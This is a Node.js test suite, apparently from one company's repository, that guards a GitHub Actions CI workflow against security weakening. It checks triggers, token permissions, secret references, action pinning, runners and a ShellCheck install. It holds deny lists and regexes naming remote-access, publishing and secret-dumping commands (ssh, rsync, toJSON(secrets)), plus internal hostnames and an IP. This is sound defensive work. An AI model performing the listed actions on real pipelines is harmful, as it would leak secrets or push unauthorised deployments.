'use strict';

/**
 * CI WORKFLOW SAFETY GUARD — Phase 1B (test-only).
 *
 * `.github/workflows/ci.yml` is the one file in this repository that GitHub executes on its own
 * infrastructure, on every pull request, including pull requests from people we do not know. It is
 * therefore the most security-sensitive file we have, and it is the easiest to weaken by accident:
 * adding one `secrets.*` line, one `pull_request_target`, or one unpinned action changes the trust model
 * completely while still looking like a small, reasonable diff.
 *
 * This guard asserts SECURITY PROPERTIES, not formatting, so the KNOWN dangerous mutations are caught even
 * when rewritten across several lines, quoted differently, or written in flow style — the synthetic
 * self-tests at the bottom prove that for each one Fable identified. It is a backstop, NOT a replacement
 * for human review: a static scanner cannot recognise every command or hostname a future PR might build
 * dynamically. Its job is to make the common, easy-to-miss weakenings fail loudly, not to be a complete
 * malware detector.
 *
 * Two scanning surfaces, deliberately:
 *
 *   CODE          — comments stripped. Used for STRUCTURE (triggers, permissions, pinning, jobs).
 *                   Necessary because this workflow's own comments explain why `pull_request_target`,
 *                   secrets, and self-hosted runners are banned — so a naive raw scan would fail on the
 *                   documentation that exists to keep us safe.
 *
 *   ACTIVE_LINES  — every line that is NOT a whole-line comment, kept RAW. Used for DANGEROUS COMMANDS.
 *                   Comment-stripping alone would be exploitable here: `run: echo "#"; rsync ...` has its
 *                   payload hidden after a `#`, and stripping would erase the rsync along with it. So the
 *                   command scan never strips — it only skips lines that are entirely a comment.
 *
 * Reads files only. No network, no database, no production system, no Mission Control.
 */

const test = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const path = require('node:path');

const { REPO_ROOT } = require('./_helpers');

const WORKFLOW_REL = '.github/workflows/ci.yml';
const WORKFLOW_ABS = path.join(REPO_ROOT, WORKFLOW_REL);

const RAW = fs.existsSync(WORKFLOW_ABS) ? fs.readFileSync(WORKFLOW_ABS, 'utf8') : '';

/** Strip `# …` comments (whole-line and trailing). Structure only — never used for command scanning. */
function stripComments(yaml) {
  return yaml.replace(/(^|\s)#.*$/gm, '$1');
}

/** Lines that carry actual workflow content, kept verbatim. A whole-line comment is not content. */
function activeLines(yaml) {
  return yaml
    .split(/\r?\n/)
    .filter((l) => !/^\s*#/.test(l));
}

/** Remove one layer of surrounding single or double quotes from a YAML scalar/key. */
function dequote(s) {
  return String(s).trim().replace(/^(['"])([\s\S]*)\1$/, '$2').trim();
}

/**
 * Extract the SET of trigger event names under top-level `on`, whatever the YAML surface form.
 *
 * This is the F1 repair. The old guard matched `^  <name>:` — so a quoted key (`"pull_request_target":`)
 * or a flow mapping (`on: {pull_request_target: {}}`) sailed straight through the one check whose entire
 * job is to keep dangerous triggers out. Fable proved both evasions. Triggers are a SEMANTIC property;
 * this reads them semantically instead of by formatting.
 *
 * Handles: `on:` / `"on":` / `'on':`; keys unquoted, single- or double-quoted; block mappings; flow
 * mappings `on: {a: {}, b: {}}`; a single scalar `on: push`; and a flow sequence `on: [push, pull_request]`.
 * Returns a lower-cased Set of event names, or null if no `on` key is found.
 */
function extractTriggers(code) {
  const m = code.match(/^(["']?)on\1[ \t]*:(.*)$/m);
  if (!m) return null;

  const keys = new Set();
  const add = (raw) => {
    const k = dequote(raw).toLowerCase();
    if (/^[a-z_][a-z0-9_]*$/.test(k)) keys.add(k);
  };

  const inline = m[2].trim();

  if (inline.startsWith('{')) {
    // Flow mapping. Capture identifiers that sit immediately before a ':' at brace depth 1.
    let depth = 0, token = '', capturing = false;
    for (const ch of inline) {
      if (ch === '{' || ch === '[') { depth++; if (depth === 1) { capturing = true; token = ''; } continue; }
      if (ch === '}' || ch === ']') { depth--; continue; }
      if (depth === 1) {
        if (ch === ':') { if (capturing) add(token); capturing = false; token = ''; }
        else if (ch === ',') { capturing = true; token = ''; }
        else if (capturing) token += ch;
      }
    }
  } else if (inline.startsWith('[')) {
    inline.replace(/[[\]]/g, '').split(',').forEach(add);
  } else if (inline) {
    add(inline); // single scalar: `on: push`
  } else {
    // Block mapping: child keys at the first indent level under `on:`.
    const after = code.slice(m.index + m[0].length).split(/\r?\n/);
    let childIndent = null;
    for (const line of after) {
      if (line.trim() === '') continue;
      const indent = line.match(/^[ \t]*/)[0].length;
      if (indent === 0) break; // dedent to top level ends the block
      if (/^[ \t]*#/.test(line)) continue;
      if (childIndent === null) childIndent = indent;
      if (indent !== childIndent) continue;
      const km = line.match(/^[ \t]*(["']?)([a-z_][a-z0-9_]*)\1[ \t]*:/i);
      if (km) add(km[2]);
    }
  }
  return keys;
}

/**
 * Find every permission grant that means WRITE, at any level, in any surface form — the F2 repair.
 *
 * The old detector matched only `<scope>: write`, so `permissions: write-all` (the broadest possible
 * grant) and a job-level escalation both evaded it. Permission values are always simple scalars
 * (read/write/none) — never nested — so a value-oriented scan is safe and small.
 *
 * Returns an array of human-readable offenders (e.g. `permissions: write-all`, `packages: write`).
 */
function writeGrants(code) {
  const bad = [];
  const re = /^([ \t]*)(["']?)permissions\2[ \t]*:(.*)$/gim;
  let m;
  while ((m = re.exec(code)) !== null) {
    const indent = m[1].length;
    const inline = m[3].trim();

    if (/^["']?(write|write-all|read-all)["']?$/i.test(inline)) {
      bad.push(`permissions: ${dequote(inline)}`);
      continue;
    }
    if (inline.startsWith('{')) {
      // Flow map of scope: value. Values are scalars, so split on top-level commas.
      const inner = inline.replace(/^\{/, '').replace(/\}\s*$/, '');
      for (const pair of inner.split(',')) {
        const idx = pair.indexOf(':');
        if (idx < 0) continue;
        if (/write/i.test(dequote(pair.slice(idx + 1)))) bad.push(pair.trim());
      }
      continue;
    }
    if (inline === '') {
      // Block map: scope lines at the first deeper indent.
      const after = code.slice(m.index + m[0].length).split(/\r?\n/);
      let childIndent = null;
      for (const line of after) {
        if (line.trim() === '') continue;
        const ind = line.match(/^[ \t]*/)[0].length;
        if (ind <= indent) break;
        if (/^[ \t]*#/.test(line)) continue;
        if (childIndent === null) childIndent = ind;
        if (ind !== childIndent) continue;
        const pm = line.match(/^[ \t]*(["']?)([a-z0-9_-]+)\1[ \t]*:[ \t]*(["']?)([a-z-]+)\3/i);
        if (pm && /write/i.test(pm[4])) bad.push(`${pm[2]}: ${pm[4]}`);
      }
    }
    // inline `{}` (ci-gate) or a stray scalar already handled above → no grant.
  }
  return bad;
}

const CODE = stripComments(RAW);
const ACTIVE = activeLines(RAW);
const ACTIVE_TEXT = ACTIVE.join('\n');

/* ── Dangerous-pattern definitions, shared by the real scan and the synthetic self-tests ─────────── */

/** Remote-access / deploy / publish tooling. Matched as COMMANDS, not as English words. */
const DANGEROUS_COMMANDS = [
  { name: 'ssh', re: /(^|[\s;&|(`$])ssh\s/m },
  { name: 'scp', re: /(^|[\s;&|(`$])scp\s/m },
  { name: 'sftp', re: /(^|[\s;&|(`$])sftp\s/m },
  { name: 'rsync', re: /(^|[\s;&|(`$])rsync\s/m },
  { name: 'ftp', re: /(^|[\s;&|(`$])ftp\s/m },
  { name: 'lftp', re: /(^|[\s;&|(`$])lftp\s/m },
  { name: 'git push', re: /(^|[\s;&|(`$])git\s+push\b/m },
  { name: 'gh release', re: /(^|[\s;&|(`$])gh\s+release\b/m },
  // Targeted GitHub-token abuse: `gh api` with a mutating verb writes to the repo with the workflow's own
  // token. Read-only `gh api repos/o/r` (no -X / --method) is deliberately NOT flagged. (F6)
  { name: 'gh api mutation', re: /(^|[\s;&|(`$])gh\s+api\b[^\n]*?(-X[ \t]*|--method[ \t]*=?)(POST|PUT|PATCH|DELETE)/mi },
  { name: 'npm publish', re: /(^|[\s;&|(`$])npm\s+publish\b/m },
  { name: 'docker push', re: /(^|[\s;&|(`$])docker\s+(push|login)\b/m },
  { name: 'aws cli', re: /(^|[\s;&|(`$])aws\s/m },
  { name: 'kubectl', re: /(^|[\s;&|(`$])kubectl\s/m },
  { name: 'systemctl / service restart', re: /(^|[\s;&|(`$])(systemctl|service)\s/m },
  { name: 'artifact upload action', re: /uses:\s*\S*upload-artifact/m },
  { name: 'release/publish action', re: /uses:\s*\S*(create-release|action-gh-release|publish)/m },
];

/**
 * BUILD-TOOL commands (MSI packaging / Authenticode signing). These are NOT deployment — they are a build
 * step — and Phase 1C legitimately runs them EPHEMERALLY inside the `authenticode-readiness` job (WiX build
 * + self-signed test signing, nothing uploaded). They must NOT appear ANYWHERE ELSE in the workflow; the
 * readiness job's own safety (no upload, no publish, no Production mode, cleanup) is enforced by
 * tests/repo/authenticode_readiness.test.js.
 */
const BUILD_TOOL_COMMANDS = [
  { name: 'msiexec', re: /(^|[\s;&|(`$])msiexec\b/mi },
  { name: 'signtool', re: /(^|[\s;&|(`$])signtool\b/mi },
  { name: 'WiX / MSI build', re: /(^|[\s;&|(`$])(candle|light|wix)\b|build-templates\.ps1|\.wxs\b|\.msi\b/mi },
];

/** The whole set, for the guard self-test (a dangerous fragment must be caught regardless of tier). */
const ALL_COMMANDS = DANGEROUS_COMMANDS.concat(BUILD_TOOL_COMMANDS);

/** Isolate a named job's block from the workflow, or '' if absent. */
function jobBlock(code, jobId) {
  const m = code.match(new RegExp(`^ {2}${jobId}:\\s*$([\\s\\S]*?)(?=^ {2}[a-z-]+:\\s*$|(?![\\s\\S]))`, 'm'));
  return m ? m[1] : '';
}

const REQUIRED_ON_PULL_REQUEST = Object.freeze([
  'repo-guards',
  'shellcheck',
  'realtime-backend',
  'php-lint',
  'portal-db-tenancy',
]);

const DEFERRED_ON_PULL_REQUEST = Object.freeze([
  'agent-macos-native',
  'agent-linux',
  'agent-windows',
  'authenticode-readiness',
  'onboarding-browser',
]);

/** Read the gate's exact pull-request-only skipped-job allowlist, or fail closed with null. */
function pullRequestSkipAllowlist(block) {
  const match = stripComments(block).match(
    /if \[ "\$GITHUB_EVENT_NAME" = "pull_request" \] && \[ "\$result" = "skipped" \]; then\s+case "\$name" in\s+([a-z-]+(?:\|[a-z-]+)*)\)\s+echo "deferred \$name -> main"\s+continue\s+;;\s+esac\s+fi/m
  );
  return match ? match[1].split('|') : null;
}

/** Pin the gate's result fold and final nonzero exit around the exact PR-deferred policy. */
function ciGatePolicyViolations(block) {
  const code = stripComments(block);
  const violations = [];
  const resultConditions = (code.match(/^\s*if \[[^\n]*\$result[^\n]*\]; then\s*$/gm) || [])
    .map((line) => line.trim());
  const expectedConditions = [
    'if [ "$result" = "success" ]; then',
    'if [ "$GITHUB_EVENT_NAME" = "pull_request" ] && [ "$result" = "skipped" ]; then',
  ];
  if (JSON.stringify(resultConditions) !== JSON.stringify(expectedConditions)) {
    violations.push('result-conditions');
  }

  const allowlist = pullRequestSkipAllowlist(code);
  if (!allowlist || JSON.stringify([...allowlist].sort()) !==
      JSON.stringify([...DEFERRED_ON_PULL_REQUEST].sort())) {
    violations.push('skip-allowlist');
  }

  if ((code.match(/\bcontinue\b/g) || []).length !== 2) violations.push('continue-count');

  const statusAssignments = (code.match(/^\s*status\s*=[^\n]+$/gm) || []).map((line) => line.trim());
  if (JSON.stringify(statusAssignments) !== JSON.stringify(['status=0', 'status=1'])) {
    violations.push('status-assignments');
  }

  const resultAssignments = (code.match(/^\s*result\s*=[^\n]+$/gm) || []).map((line) => line.trim());
  if (JSON.stringify(resultAssignments) !== JSON.stringify(['result="${entry#*:}"'])) {
    violations.push('result-assignment');
  }

  if (!/fi\s+echo "FAILED  \$name -> '\$result'"\s+status=1\s+done/m.test(code)) {
    violations.push('failure-fallback');
  }
  if (!/done\s+if \[ "\$status" -ne 0 \]; then\s+echo ""\s+echo "ci-gate FAILED\. A mandatory job did not succeed\."\s+exit 1\s+fi\s+echo ""\s+echo "ci-gate passed for \$GITHUB_EVENT_NAME\."/m.test(code)) {
    violations.push('final-status-exit');
  }
  if (/\b(?:break|return)\b|\bexit\s+0\b/.test(code)) violations.push('early-success-path');
  return violations;
}

const CI_GATE_RESULTS = Object.freeze([
  ['repo-guards', 'R_REPO_GUARDS'],
  ['agent-macos-native', 'R_AGENT_MACOS'],
  ['shellcheck', 'R_SHELLCHECK'],
  ['realtime-backend', 'R_REALTIME'],
  ['php-lint', 'R_PHP_LINT'],
  ['portal-db-tenancy', 'R_PORTAL_DB'],
  ['agent-linux', 'R_AGENT_LINUX'],
  ['agent-windows', 'R_AGENT'],
  ['authenticode-readiness', 'R_AUTHENTICODE'],
  ['onboarding-browser', 'R_ONBOARDING_BROWSER'],
]);

/** Require every ci-gate dependency to be bound to, and checked through, its exact job result. */
function ciGateResultViolations(block) {
  const code = stripComments(block);
  const violations = [];
  const envSection = code.match(/^\s{8}env:\s*$([\s\S]*?)^\s{8}run:\s*\|\s*$/m);
  const runSection = code.match(/^\s{8}run:\s*\|\s*$([\s\S]*)$/m);
  const loopSection = runSection && runSection[1].match(/^\s*for entry in\s*\\\s*$([\s\S]*?)^\s*do\s*$/m);
  const bindings = envSection
    ? envSection[1].split(/\r?\n/).map((line) =>
      line.match(/^\s+(R_[A-Z_]+):\s*\$\{\{\s*needs\.([a-z-]+)\.result\s*\}\}\s*$/)).filter(Boolean)
    : [];
  const statusChecks = loopSection
    ? loopSection[1].split(/\r?\n/).map((line) =>
      line.match(/^\s*"([a-z-]+):\$\{(R_[A-Z_]+):-<did-not-run>\}"\s*\\?\s*$/)).filter(Boolean)
    : [];

  for (const [jobId, variable] of CI_GATE_RESULTS) {
    const exactBindings = bindings.filter((match) => match[1] === variable && match[2] === jobId);
    const exactStatusChecks = statusChecks.filter((match) => match[1] === jobId && match[2] === variable);
    if (exactBindings.length !== 1) violations.push(`result-binding:${jobId}`);
    if (exactStatusChecks.length !== 1) violations.push(`status-check:${jobId}`);
  }
  return violations;
}

const SHELLCHECK_VERSION = '0.11.0';
const SHELLCHECK_SHA256 = '8c3be12b05d5c177a04c29e3c78ce89ac86f1595681cab149b65b97c4e227198';
const SHELLCHECK_URL =
  'https://github.com/koalaman/shellcheck/releases/download/v0.11.0/shellcheck-v0.11.0.linux.x86_64.tar.xz';
const SHELLCHECK_SCRIPTS = Object.freeze([
  'agent-linux/packaging/postinst',
  'agent-linux/packaging/postrm',
  'agent-linux/packaging/preinst',
  'agent-linux/packaging/prerm',
  'agent-linux/scripts/build.sh',
  'agent-linux/scripts/install.sh',
  'agent-linux/scripts/package-deb.sh',
  'agent-linux/scripts/uninstall.sh',
  'agent-mac/build.sh',
  'agent-mac/install.sh',
  'agent-mac/uninstall.sh',
  'tools/deploy/build_migration.sh',
  'tools/deploy/build_release.sh',
  'tools/deploy/confirm_deploy.sh',
  'tools/deploy/confirm_migration.sh',
  'tools/deploy/lib.sh',
  'tools/deploy/migration_lib.sh',
  'tools/deploy/receiver.sh',
  'tools/deploy/recover_phase4a4_failed_verification_29515119556.sh',
  'tools/deploy/remote_apply.sh',
  'tools/deploy/remote_migrate.sh',
  'tools/deploy/revalidate_after_approval.sh',
  'tools/deploy/run_remote.sh',
  'tools/deploy/ssh_setup.sh',
  'tools/deploy/tests/onboarding_tutorial_migration_scenarios.sh',
  'tools/deploy/tests/run_migration_scenarios.sh',
  'tools/deploy/tests/run_recovery_scenarios.sh',
  'tools/deploy/tests/run_scenarios.sh',
  'tools/deploy/validate_gate.sh',
  'tools/deploy/verify_archive.sh',
]);

/** Extract the literal, single-quoted entries in the ShellCheck job's expected_scripts array. */
function extractShellcheckScripts(block) {
  const match = block.match(/expected_scripts=\(\s*\n([\s\S]*?)^\s*\)/m);
  if (!match) return null;
  const scripts = [];
  for (const line of match[1].split(/\r?\n/)) {
    if (line.trim() === '') continue;
    const entry = line.trim().match(/^'([^']+)'$/);
    if (!entry) return null;
    scripts.push(entry[1]);
  }
  return scripts;
}

/** Remove exactly one complete, single-quoted expected_scripts entry without assuming LF line endings. */
function removeExpectedShellcheckScriptEntry(source, scriptPath) {
  assert.equal(typeof source, 'string', 'the ShellCheck mutation source must be text');
  assert.equal(typeof scriptPath, 'string', 'the ShellCheck mutation path must be text');

  const escapedScriptPath = scriptPath.replace(/[.*+?^$(){}|[\]\\]/g, '\\$&');
  const exactEntryLine = new RegExp(
    "^[ \\t]*'" + escapedScriptPath + "'[ \\t]*\\r?\\n",
    'gm'
  );
  const matches = [...source.matchAll(exactEntryLine)];
  assert.equal(
    matches.length,
    1,
    'expected exactly one complete quoted array-entry line for ' + scriptPath
  );

  const mutated = source.replace(exactEntryLine, '');
  assert.notEqual(mutated, source, 'the ShellCheck script-list mutation must alter its fixture');
  assert.equal(
    source.length - mutated.length,
    matches[0][0].length,
    'the ShellCheck script-list mutation must remove exactly one intended line'
  );
  assert.equal(
    [...mutated.matchAll(exactEntryLine)].length,
    0,
    'the exact ShellCheck script-list entry must be absent after mutation'
  );
  return mutated;
}

/**
 * Evaluate the reproducible ShellCheck job as a security contract. This same detector is exercised against
 * deliberate mutations below so the guard cannot become a collection of unproved regular expressions.
 */
function shellcheckGateViolations(block) {
  const violations = [];
  const add = (name) => { if (!violations.includes(name)) violations.push(name); };

  if (!block.includes(`shellcheck_version='${SHELLCHECK_VERSION}'`) ||
      !block.includes(`shellcheck_url='${SHELLCHECK_URL}'`)) add('version-pin');
  if (!block.includes(`shellcheck_sha256='${SHELLCHECK_SHA256}'`) ||
      !/sha256sum --check --strict/.test(block)) add('checksum');
  if (!/curl[\s\S]*?--proto '=https'[\s\S]*?--proto-redir '=https'[\s\S]*?"\$shellcheck_url"/.test(block)) {
    add('https-only-download');
  }
  if (!/mktemp -d "\$\{RUNNER_TEMP:\?\}\/milepost-shellcheck\.XXXXXX"/.test(block) ||
      /\brm\s+(?:-[A-Za-z]*r[A-Za-z]*|--recursive)\b/.test(block)) add('ephemeral-temp');

  const downloadAt = block.indexOf('curl \\');
  const checksumAt = block.indexOf('sha256sum --check --strict');
  const extractAt = block.indexOf('tar -xJf');
  const versionAt = block.indexOf('version_output=');
  const lintAt = block.indexOf('env -u SHELLCHECK_OPTS');
  if (!(downloadAt >= 0 && downloadAt < checksumAt && checksumAt < extractAt && extractAt < versionAt && versionAt < lintAt)) {
    add('verification-order');
  }

  if (!/version_output=\$\("\$shellcheck_binary" --version\)/.test(block) ||
      !/printf '%s\\n' "\$version_output"/.test(block) ||
      !/"\$installed_version" != "\$shellcheck_version"/.test(block)) add('version-assertion');

  if (!block.includes('rendered_mac_installer="$work_dir/mac-installer-rendered.sh"') ||
      !block.includes('mp_mac_installer_script(') ||
      !block.includes('bash -n "$rendered_mac_installer"') ||
      !/env -u SHELLCHECK_OPTS "\$shellcheck_binary"[\s\S]*?--shell=bash[\s\S]*?"\$rendered_mac_installer"/.test(block)) {
    add('rendered-mac-installer');
  }

  const scripts = extractShellcheckScripts(block);
  if (!scripts || JSON.stringify(scripts) !== JSON.stringify(SHELLCHECK_SCRIPTS)) add('script-list');
  if (!/git ls-files -z 'agent-linux\/packaging\/\*' 'agent-linux\/scripts\/\*\.sh' \\\s*'agent-mac\/\*\.sh' 'tools\/deploy\/\*\.sh' 'tools\/deploy\/tests\/\*\.sh'/.test(block) ||
      !/LC_ALL=C sort -z/.test(block) ||
      !/if \[ "\$\{#tracked_scripts\[@\]\}" -ne "\$\{#expected_scripts\[@\]\}" \]; then/.test(block) ||
      !/"\$\{tracked_scripts\[\$index\]\}" != "\$\{expected_scripts\[\$index\]\}"/.test(block)) {
    add('tracked-list-parity');
  }

  if (!/for script in "\$\{expected_scripts\[@\]\}"; do[\s\S]*?bash -n "\$script"[\s\S]*?done/.test(block)) {
    add('script-syntax');
  }

  const continuation = String.fromCharCode(92);
  const normalizedBlock = block.split(/\r?\n/).map((line) => line.trim()).join('\n').trimEnd();
  const requiredInvocation = [
    'env -u SHELLCHECK_OPTS "$shellcheck_binary" ' + continuation,
    '--norc ' + continuation,
    '--external-sources ' + continuation,
    '--source-path=. ' + continuation,
    '--format=gcc ' + continuation,
    '"${expected_scripts[@]}"',
  ].join('\n');
  if (!normalizedBlock.includes(requiredInvocation)) add('unmasked-invocation');
  const renderedInvocation = [
    'env -u SHELLCHECK_OPTS "$shellcheck_binary" ' + continuation,
    '--norc ' + continuation,
    '--shell=bash ' + continuation,
    '--format=gcc ' + continuation,
    '"$rendered_linux_installer"',
  ].join('\n');
  if (!/mp_linux_installer_script\([\s\S]*?> "\$rendered_linux_installer"/.test(block)
      || !/\/bin\/bash -n "\$rendered_linux_installer"/.test(block)
      || !normalizedBlock.endsWith(renderedInvocation)) {
    add('rendered-bootstrap');
  }
  if (/continue-on-error|\|\|\s*(?:true|exit\s+0)|set\s+\+e|--severity(?:=|\s)|--exclude(?:=|\s)|--enable(?:=|\s)|--include(?:=|\s)/i.test(block)) {
    add('lint-masking');
  }

  const directDeploymentScript = block.split(/\r?\n/).some((line) => {
    const command = line.trim();
    if (/^'tools\/deploy\/(?:tests\/)?[A-Za-z0-9_.-]+\.sh'$/.test(command)) return false;
    return /(?:^|[;&|]\s*)["']?(?:\.\/)?tools\/deploy\/(?:tests\/)?[A-Za-z0-9_.-]+\.sh["']?(?:\s|$)/.test(command);
  });
  if (/^\s*environment:|\$\{\{\s*secrets\.|milepost-production/m.test(block) ||
      /(^|[;&|]\s*|\brun:\s*)\s*(?:bash|sh|source|\.)\s+["']?tools\/deploy\//m.test(block) ||
      directDeploymentScript || /(^|[\s;&|])(?:ssh|scp|sftp|rsync)\s/m.test(block)) add('deployment-capability');

  return violations;
}

/** 8 West infrastructure. None of it may appear in a file GitHub executes. */
const INFRA_REFS = [
  { name: 'portal host', re: /support\.8westit\.com/i },
  { name: 'Mission Control host', re: /mc\.8westit\.com/i },
  { name: 'realtime host', re: /rt\.8westit\.com/i },
  { name: 'any 8westit host', re: /\b[\w.-]*8westit\.com\b/i },
  { name: 'Mission Control IP', re: /\b45\.33\.125\.99\b/ },
  { name: 'production docroot', re: /public_html/i },
  { name: 'milepost-rt checkout path', re: /\/opt\/milepost/i },
  { name: 'hosting provider', re: /\b(hostgator|cpanel|linode)\b/i },
  { name: 'RustDesk relay', re: /\b(hbbs|hbbr)\b/i },
];

/** Untrusted, attacker-authored text that must never reach a shell. */
const UNTRUSTED_CONTEXTS = [
  { name: 'github.event.*', re: /\$\{\{\s*github\.event\./ },
  { name: 'github.head_ref', re: /\$\{\{\s*github\.head_ref/ },
];

/**
 * Deliberate exposure of a secret or the auto-provided token — the F4 repair.
 *
 * The workflow always receives a read-only GITHUB_TOKEN; the rule is that it must not deliberately hand
 * that token — or any secret — to a command or a custom env var. The old check saw only `${{ secrets.X }}`
 * and missed `toJSON(secrets)` (dumps ALL secrets) and `${{ github.token }}`. These run against CODE, so a
 * comment explaining the token model is stripped first and is not flagged.
 */
const SECRET_CONTEXTS = [
  { name: '${{ secrets.NAME }}', re: /\$\{\{\s*secrets\s*\./ },
  { name: "${{ secrets['NAME'] }}", re: /\$\{\{\s*secrets\s*\[/ },
  { name: '${{ toJSON(secrets) }}', re: /\$\{\{\s*toJSON\s*\(\s*secrets\b/i },
  { name: '${{ github.token }}', re: /\$\{\{\s*github\s*\.\s*token\b/ },
  { name: "${{ github['token'] }}", re: /\$\{\{\s*github\s*\[\s*['"]token['"]\s*\]/ },
];

/**
 * PowerShell failure suppression — the F5 repair. `set -euo pipefail` protects bash, but on the Windows
 * job a PR could add `$ErrorActionPreference = 'SilentlyContinue'` (or `-ErrorAction SilentlyContinue`) to
 * swallow a failing build/harness and green the job. The approved `= 'Stop'` is not matched. Focused on
 * failure suppression only — this is not a general PowerShell malware detector.
 */
const PS_ERROR_SUPPRESSION = [
  { name: "$ErrorActionPreference = SilentlyContinue/Continue/Ignore",
    re: /\$ErrorActionPreference\s*=\s*["']?(SilentlyContinue|Continue|Ignore)["']?/i },
  { name: "-ErrorAction / -ea SilentlyContinue/Continue/Ignore",
    re: /-(ErrorAction|ea)\s+["']?(SilentlyContinue|Continue|Ignore)["']?/i },
];

/* ── 1. Existence ───────────────────────────────────────────────────────────────────────────────── */

test('the CI workflow exists', () => {
  assert.ok(fs.existsSync(WORKFLOW_ABS), `${WORKFLOW_REL} must exist`);
  assert.ok(RAW.trim().length > 0, `${WORKFLOW_REL} must not be empty`);
});

/* ── 2-3. Triggers ──────────────────────────────────────────────────────────────────────────────── */

const BANNED_TRIGGERS = ['pull_request_target', 'workflow_run', 'schedule', 'repository_dispatch', 'release', 'deployment', 'deployment_status'];

test('only the approved triggers are configured (quote- and flow-style-insensitive)', () => {
  const triggers = extractTriggers(CODE);
  assert.ok(triggers, 'the workflow must declare a top-level `on` trigger set');

  assert.deepEqual(
    [...triggers].sort(), ['pull_request', 'push', 'workflow_dispatch'].sort(),
    'The active trigger set must be exactly pull_request, push and workflow_dispatch. Found: ' +
      [...triggers].sort().join(', ')
  );

  // `push` must be scoped to main — an unscoped push trigger would run on every branch.
  assert.ok(
    /push:\s*\n\s*branches:\s*\[\s*main\s*\]/.test(CODE) || /push:\s*\n\s*branches:\s*\n\s*-\s*main\s*\n/.test(CODE),
    'the push trigger must be limited to the main branch'
  );
});

test('no privileged or scheduled trigger is present (in any surface form)', () => {
  const triggers = extractTriggers(CODE) || new Set();
  const found = BANNED_TRIGGERS.filter((t) => triggers.has(t));
  assert.deepEqual(
    found, [],
    'BANNED trigger(s) present: ' + found.join(', ') + '\n' +
      'pull_request_target in particular runs with the BASE repository\'s token and secrets while checking\n' +
      'out code a fork controls — it is the single most common way CI gets compromised. This check reads the\n' +
      'trigger set semantically, so quoting or flow-style cannot hide a banned trigger.'
  );
});

/* ── 4. Permissions ─────────────────────────────────────────────────────────────────────────────── */

test('the workflow token is read-only and grants no write scope at any level', () => {
  // The workflow-level grant must remain exactly `contents: read`.
  assert.ok(
    /^permissions:\s*\n\s+contents:\s*read\s*$/m.test(CODE),
    'the workflow must declare top-level `permissions:` with `contents: read`'
  );
  // No WRITE grant anywhere — top-level or job-level, block or flow, quoted or not, including the
  // catch-all `write-all` / `read-all`. (F2)
  const grants = writeGrants(CODE);
  assert.deepEqual(
    grants, [],
    'A write permission is granted: ' + grants.join(' | ') + '.\n' +
      'The CI baseline must never write, at any level. `write-all` and `read-all` are also rejected —\n' +
      'a job-level `permissions: write-all` was the exact escalation this check now closes.'
  );
});

/* ── 5-7. Secrets, environments, runners ────────────────────────────────────────────────────────── */

test('no secret or auto-provided token is deliberately exposed', () => {
  const hits = SECRET_CONTEXTS.filter((s) => s.re.test(CODE)).map((s) => s.name);
  assert.deepEqual(
    hits, [],
    'The workflow exposes a secret or the auto-provided token: ' + hits.join(', ') + '\n' +
      'It must reference no repository/environment secret, and must not deliberately pass the read-only\n' +
      'GITHUB_TOKEN (${{ github.token }}) or dump all secrets via toJSON(secrets) into a command or env var.'
  );
});

test('no protected environment is configured', () => {
  assert.ok(
    !/^\s*environment:\s*\S/m.test(CODE),
    'An `environment:` is configured. Environments carry secrets and deployment protection rules; this\n' +
      'workflow deploys nothing and must not reference one.'
  );
});

test('no self-hosted runner is used', () => {
  assert.ok(
    !/self-hosted/i.test(CODE),
    'A self-hosted runner is referenced. A self-hosted runner would execute UNTRUSTED pull-request code\n' +
      'on 8 West hardware. GitHub-hosted runners only.'
  );
  const runners = [...CODE.matchAll(/runs-on:\s*(.+)$/gm)].map((m) => m[1].trim());
  assert.ok(runners.length > 0, 'at least one job must declare runs-on');
  for (const r of runners) {
    assert.ok(
      /^(ubuntu|windows|macos)-[\d.]+/.test(r),
      `runs-on "${r}" must be a fixed GitHub-hosted image label (e.g. ubuntu-24.04), not a floating or self-hosted label`
    );
  }
});

/* ── 8-10. Checkout and action pinning ──────────────────────────────────────────────────────────── */

test('every checkout disables credential persistence', () => {
  const checkouts = (CODE.match(/uses:\s*actions\/checkout@/g) || []).length;
  const disabled = (CODE.match(/persist-credentials:\s*false/g) || []).length;
  assert.ok(checkouts > 0, 'the workflow must check out the repository somewhere');
  assert.equal(
    disabled, checkouts,
    `${checkouts} checkout step(s) but only ${disabled} set persist-credentials: false. A persisted token\n` +
      'is left on disk in the workspace, where any subsequent step — including one a PR author added — can use it.'
  );
});

test('every action is pinned to a full 40-character commit SHA', () => {
  const uses = [...CODE.matchAll(/uses:\s*([^\s]+)/g)].map((m) => m[1]);
  assert.ok(uses.length > 0, 'the workflow must use at least one action');

  const unpinned = uses.filter((u) => !/@[0-9a-f]{40}$/.test(u));
  assert.deepEqual(
    unpinned, [],
    'Action(s) not pinned to a full commit SHA: ' + unpinned.join(', ') + '\n' +
      'A tag is mutable — whoever controls the action repo can repoint v4 at new code, which then runs\n' +
      'with our token. A SHA cannot be moved.'
  );
});

test('no floating action tag is used', () => {
  const floating = [...CODE.matchAll(/uses:\s*[^\s]+@(v?\d+(\.\d+)*|main|master|latest|HEAD)\s*$/gm)].map((m) => m[0].trim());
  assert.deepEqual(floating, [], 'Floating action ref(s): ' + floating.join(', '));
});

/* ── 11-13. No deployment, no infrastructure, no database ───────────────────────────────────────── */

test('no remote-access, deployment, or publishing command exists anywhere in the workflow', () => {
  const hits = DANGEROUS_COMMANDS.filter((d) => d.re.test(ACTIVE_TEXT)).map((d) => d.name);
  assert.deepEqual(
    hits, [],
    'Prohibited command/action in the workflow: ' + hits.join(', ') + '\n' +
      'CI has no deployment path and publishes/uploads nothing — anywhere, including the readiness job.'
  );
});

test('MSI/signing build tools appear ONLY inside the ephemeral authenticode-readiness job', () => {
  // Building/signing an MSI is a build step, allowed ephemerally in the readiness job (Phase 1C), never
  // elsewhere. Isolate that job's block from the ACTIVE text, remove it, and assert no build-tool command
  // remains in the rest. (Everything here is derived from ACTIVE_TEXT so the block actually matches.)
  const readiness = jobBlock(ACTIVE_TEXT, 'authenticode-readiness');
  assert.ok(readiness.length > 0, 'the authenticode-readiness job must exist');
  const outside = ACTIVE_TEXT.replace(readiness, '\n');
  const hits = BUILD_TOOL_COMMANDS.filter((d) => d.re.test(outside)).map((d) => d.name);
  assert.deepEqual(
    hits, [],
    'MSI/signing build tool used outside the readiness job: ' + hits.join(', ') + '\n' +
      'Only the authenticode-readiness job may build/sign an MSI, and only ephemerally.'
  );
});

